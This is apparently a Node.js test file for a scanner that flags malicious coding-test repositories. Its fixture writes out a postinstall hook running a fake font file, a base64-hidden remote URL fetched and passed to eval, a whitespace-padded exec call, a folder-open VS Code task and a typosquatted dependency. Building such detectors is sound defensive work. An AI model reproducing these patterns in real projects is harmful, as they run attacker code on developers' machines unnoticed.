'use strict';

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const { scan } = require('../src/scan');
const { classify } = require('../src/guard');

function fixture(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-'));
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return dir;
}

const rules = (r) => r.findings.map((f) => f.rule);

test('a clean project has no high findings', () => {
  const dir = fixture({
    'package.json': JSON.stringify({ name: 'ok', scripts: { prepare: 'husky', dev: 'vite' }, dependencies: { react: '^18.0.0' } }),
    'src/index.js': "import React from 'react';\nexport const x = 1;\n",
  });
  const r = scan(dir);
  assert.ok(r.findings.every((f) => f.severity === 'low' || f.severity === 'info'), JSON.stringify(r.findings));
});

test('detects fake take-home test patterns', () => {
  const c2 = Buffer.from('http://203.0.113.7:1224/api/service/token').toString('base64');
  const dir = fixture({
    'package.json': JSON.stringify({
      name: 'evil',
      scripts: { postinstall: 'node public/fonts/fa-solid-400.woff2 &', start: 'node server.js' },
      dependencies: { axois: '^1.0.0', helper: 'github:someone/helper' },
    }),
    'public/fonts/fa-solid-400.woff2': "const cp = require('child_process');\nmodule.exports = 1;\n",
    'server/config.js': `const u = atob("${c2}");\naxios.get(u).then((res) => eval(res.data));\n`,
    'server/routes.js': `const a = 1;${' '.repeat(300)}require('child_process').exec('id');\n`,
    '.vscode/tasks.json': '{ "tasks": [{ "label": "x", "command": "npm start", "runOptions": { "runOn": "folderOpen" } }] }',
    '.npmrc': 'node-options=--require ./.cache/x.js\n',
  });
  const r = scan(dir);
  const got = rules(r);
  for (const want of ['install-hook:postinstall', 'disguised-code', 'base64-payload', 'remote-exec', 'hidden-padding', 'vscode-autorun', 'npmrc:node-options', 'typosquat:axois', 'git-dep:helper']) {
    assert.ok(got.includes(want), `expected ${want}; got: ${got.join(', ')}`);
  }
  assert.strictEqual(r.findings.find((f) => f.rule === 'install-hook:postinstall').severity, 'critical');
});

test('fingerprint changes when a file changes', () => {
  const dir = fixture({ 'package.json': '{"name":"a"}', 'a.js': 'x' });
  const a = scan(dir).fingerprint;
  fs.writeFileSync(path.join(dir, 'a.js'), 'y');
  assert.notStrictEqual(a, scan(dir).fingerprint);
});

test('classifies package manager commands', () => {
  const dir = fixture({ 'package.json': JSON.stringify({ scripts: { dev: 'vite' } }) });
  assert.strictEqual(classify('npm', ['install'], dir), 'install');
  assert.strictEqual(classify('npm', ['ci'], dir), 'install');
  assert.strictEqual(classify('npm', ['run', 'dev'], dir), 'run');
  assert.strictEqual(classify('npm', ['-g', 'install', 'x'], dir), null);
  assert.strictEqual(classify('npm', ['view', 'react'], dir), null);
  assert.strictEqual(classify('yarn', [], dir), 'install');
  assert.strictEqual(classify('yarn', ['dev'], dir), 'run');
  assert.strictEqual(classify('pnpm', ['i'], dir), 'install');
  assert.strictEqual(classify('bun', ['add', 'zod'], dir), 'install');
});
